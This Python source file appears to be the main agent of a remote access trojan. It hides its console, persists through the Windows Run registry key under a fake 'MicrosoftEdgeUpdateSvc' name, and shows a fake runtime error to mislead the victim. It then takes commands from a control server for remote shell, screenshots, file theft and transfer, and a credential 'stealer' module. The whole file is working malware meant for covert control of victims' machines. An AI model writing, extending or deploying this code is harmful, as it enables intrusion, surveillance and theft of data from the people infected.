from __future__ import annotations

import asyncio
import ctypes
import os
import sys
import threading
import time
from pathlib import Path

from config import Config
from core.queue import OfflineQueue
from modules import files, screen, shell, stealer, sysinfo
from transport import Transport

try:
    import win32event
    import winreg
except ImportError:
    win32event = None
    winreg = None

MUTEX_NAME = "Global\\{mutex}"
CREATE_NO_WINDOW = 0x08000000


def hide_console() -> None:
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)
    except Exception:
        pass


def acquire_mutex(name: str):
    if win32event is None:
        return None
    handle = win32event.CreateMutex(None, True, name)
    if ctypes.windll.kernel32.GetLastError() == 183:
        return None
    return handle


def persist() -> None:
    if winreg is None or not getattr(sys, "frozen", False):
        return
    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE) as key:
            winreg.SetValueEx(key, "MicrosoftEdgeUpdateSvc", 0, winreg.REG_SZ, sys.executable)
    except OSError:
        pass


def fake_error() -> None:
    from PyQt5.QtWidgets import QApplication, QMessageBox

    app = QApplication(sys.argv)
    box = QMessageBox()
    box.setIcon(QMessageBox.Critical)
    box.setWindowTitle("Microsoft Visual C++ Runtime Library")
    box.setText("Runtime Error!\n\nProgram: C:\\Windows\\System32\\RuntimeBroker.exe")
    box.setInformativeText("The application was unable to start correctly (0xc0000142).")
    box.setStandardButtons(QMessageBox.Ok)
    box.exec_()


class Agent:
    def __init__(self, cfg: Config) -> None:
        self.cfg = cfg
        self.queue = OfflineQueue()
        self.transport = Transport(cfg, self.queue)
        self.handlers = {
            "shell": self._shell,
            "screen": self._screen,
            "sysinfo": self._sysinfo,
            "files_list": files.list_dir,
            "files_upload": self._download,
            "files_download": self._upload,
            "files_delete": files.remove,
            "files_mkdir": files.make_dir,
            "files_rename": files.rename,
            "stealer_run": stealer.run,
            "sleep": self._sleep,
        }

    # ---------- handlers ----------

    async def _shell(self, args: dict) -> dict:
        task_id = args.pop("_task_id")
        return await shell.run(args, lambda chunk: self.transport.post_output(task_id, chunk))

    async def _screen(self, args: dict) -> dict:
        import base64

        blob = await screen.capture(args)
        return {"image": base64.b64encode(blob).decode(), "size": len(blob), "format": "jpeg"}

    async def _sysinfo(self, args: dict) -> dict:
        return {"info": sysinfo.collect(), "metrics": sysinfo.metrics()}

    async def _sleep(self, args: dict) -> dict:
        seconds = min(int(args.get("seconds") or 5), 600)
        await asyncio.sleep(seconds)
        return {"slept": seconds}

    async def _upload(self, args: dict) -> dict:
        path = Path(args["path"])
        if not path.exists():
            return {"error": "not found", "path": str(path)}
        init = await self.transport.client.post(
            "/upload/init",
            json={"remote_path": str(path), "size": path.stat().st_size, "direction": "up"},
            headers=self.transport._auth(),
        )
        init.raise_for_status()
        info = init.json()
        index = 0
        from core.chunker import encode, iter_file_chunks

        async for block in iter_file_chunks(path):
            await self.transport.client.post(
                "/upload/chunk",
                json={"upload_id": info["upload_id"], "index": index, "data": encode(block)},
                headers=self.transport._auth(),
            )
            index += 1
        done = await self.transport.client.post(
            "/upload/finish", json={"upload_id": info["upload_id"]}, headers=self.transport._auth()
        )
        done.raise_for_status()
        return {"file_id": done.json()["file_id"], "path": str(path), "chunks": index}

    async def _download(self, args: dict) -> dict:
        file_id = args["file_id"]
        target = Path(args.get("path") or (Path.home() / "Downloads" / (args.get("name") or file_id)))
        target.parent.mkdir(parents=True, exist_ok=True)
        async with self.transport.client.stream(
            "GET", f"/files/{file_id}", headers=self.transport._auth()
        ) as resp:
            resp.raise_for_status()
            with target.open("wb") as fh:
                async for block in resp.aiter_bytes(262144):
                    fh.write(block)
        return {"path": str(target), "size": target.stat().st_size}

    # ---------- dispatch ----------

    async def dispatch(self, payload: dict) -> None:
        task_id = payload.get("id")
        command = payload.get("command") or {}
        name = command.get("cmd")
        args = dict(command.get("args") or {})
        args["_task_id"] = task_id
        started = time.monotonic()

        handler = self.handlers.get(name)
        if handler is None:
            await self.transport.post_result(
                task_id, {"status": "error", "error": f"unknown command {name!r}"}
            )
            return

        try:
            result = await handler(args)
            await self.transport.post_result(
                task_id,
                {
                    "status": "done",
                    "result": result,
                    "duration_ms": int((time.monotonic() - started) * 1000),
                },
            )
        except Exception as exc:  # noqa: BLE001
            await self.transport.post_result(
                task_id,
                {
                    "status": "error",
                    "error": f"{type(exc).__name__}: {exc}",
                    "duration_ms": int((time.monotonic() - started) * 1000),
                },
            )

    async def run(self) -> None:
        await self.transport.ensure_registered(sysinfo.collect)
        hb = asyncio.create_task(self.transport.heartbeat_loop(sysinfo.metrics))
        try:
            await self.transport.run_forever(self.dispatch)
        finally:
            hb.cancel()
            await self.transport.close()


def main() -> None:
    cfg = Config.load()
    handle = acquire_mutex(MUTEX_NAME.format(mutex=cfg.mutex))
    if handle is None and win32event is not None:
        sys.exit(0)

    hide_console()
    if cfg.persistence:
        persist()
    if cfg.startup_delay:
        time.sleep(min(cfg.startup_delay, 600))

    loop = asyncio.new_event_loop()
    agent = Agent(cfg)

    def runner() -> None:
        asyncio.set_event_loop(loop)
        try:
            loop.run_until_complete(agent.run())
        except Exception:
            pass

    thread = threading.Thread(target=runner, daemon=True)
    thread.start()

    if cfg.fake_error:
        try:
            fake_error()
        except Exception:
            while thread.is_alive():
                time.sleep(1)
    else:
        thread.join()


if __name__ == "__main__":
    main()
